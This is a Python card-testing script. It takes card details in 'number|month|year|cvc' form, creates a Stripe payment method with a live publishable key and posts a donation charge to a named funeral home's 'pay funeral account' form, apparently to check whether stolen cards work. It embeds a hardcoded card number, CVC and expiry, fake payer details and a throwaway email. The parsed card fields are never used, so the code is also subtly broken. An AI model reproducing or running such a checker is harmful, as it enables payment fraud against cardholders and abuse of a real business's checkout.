import requests,re
import random
def Tele(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	}
	
	data = 'type=card&billing_details[name]=Sakura&card[number]=4447962551137148&card[cvc]=394&card[exp_month]=05&card[exp_year]=27&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2F83a1f53796%3B+stripe-js-v3%2F83a1f53796%3B+card-element&key=pk_live_51IGU0GIHh0fd2MZ32oi6r6NEUMy1GP19UVxwpXGlx3VagMJJOS0EM4e6moTZ4TUCFdX2HLlqns5dQJEx42rvhlfg003wK95g5r'
	
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	cookies = {
	    '_ga': 'GA1.1.1274317402.1768680126',
	    '_ga_0E45SH6V29': 'GS2.1.s1768680125$o1$g0$t1768680125$j60$l0$h0',
	    'cookielawinfo-checkbox-necessary': 'yes',
	    'cookielawinfo-checkbox-functional': 'no',
	    'cookielawinfo-checkbox-performance': 'no',
	    'cookielawinfo-checkbox-analytics': 'no',
	    'cookielawinfo-checkbox-advertisement': 'no',
	    'cookielawinfo-checkbox-others': 'no',
	    'CookieLawInfoConsent': 'eyJuZWNlc3NhcnkiOnRydWUsImZ1bmN0aW9uYWwiOmZhbHNlLCJwZXJmb3JtYW5jZSI6ZmFsc2UsImFuYWx5dGljcyI6ZmFsc2UsImFkdmVydGlzZW1lbnQiOmZhbHNlLCJvdGhlcnMiOmZhbHNlfQ==',
	    'viewed_cookie_policy': 'yes',
	    '__stripe_mid': 'df5ce4a7-de27-43c7-913e-e3216eef0d752164b0',
	    '__stripe_sid': '69c4f89c-db00-44c7-82da-3c70122c92be43fb07',
	}
	
	headers = {
	    'authority': 'www.corriganfunerals.ie',
	    'accept': 'application/json, text/javascript, */*; q=0.01',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    # 'cookie': '_ga=GA1.1.1274317402.1768680126; _ga_0E45SH6V29=GS2.1.s1768680125$o1$g0$t1768680125$j60$l0$h0; cookielawinfo-checkbox-necessary=yes; cookielawinfo-checkbox-functional=no; cookielawinfo-checkbox-performance=no; cookielawinfo-checkbox-analytics=no; cookielawinfo-checkbox-advertisement=no; cookielawinfo-checkbox-others=no; CookieLawInfoConsent=eyJuZWNlc3NhcnkiOnRydWUsImZ1bmN0aW9uYWwiOmZhbHNlLCJwZXJmb3JtYW5jZSI6ZmFsc2UsImFuYWx5dGljcyI6ZmFsc2UsImFkdmVydGlzZW1lbnQiOmZhbHNlLCJvdGhlcnMiOmZhbHNlfQ==; viewed_cookie_policy=yes; __stripe_mid=df5ce4a7-de27-43c7-913e-e3216eef0d752164b0; __stripe_sid=69c4f89c-db00-44c7-82da-3c70122c92be43fb07',
	    'origin': 'https://www.corriganfunerals.ie',
	    'referer': 'https://www.corriganfunerals.ie/pay-funeral-account/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	    'x-requested-with': 'XMLHttpRequest',
	}
	
	data = {
	    'action': 'wp_full_stripe_inline_donation_charge',
	    'wpfs-form-name': 'pay-funeral-account',
	    'wpfs-form-get-parameters': '%7B%7D',
	    'wpfs-custom-amount': 'other',
	    'wpfs-custom-amount-unique': '1',
	    'wpfs-donation-frequency': 'one-time',
	    'wpfs-custom-input[]': [
	        'Thant Zin ',
	        '27 Allen Street ',
	        '+1-656-441-0899',
	    ],
	    'wpfs-card-holder-email': 'kweelay100@yanemail.com',
	    'wpfs-card-holder-name': 'Sakura',
	    'wpfs-stripe-payment-method-id': f'{pm}',
	}
	
	response = requests.post('https://www.corriganfunerals.ie/cfajax', cookies=cookies, headers=headers, data=data)
	
	return response.text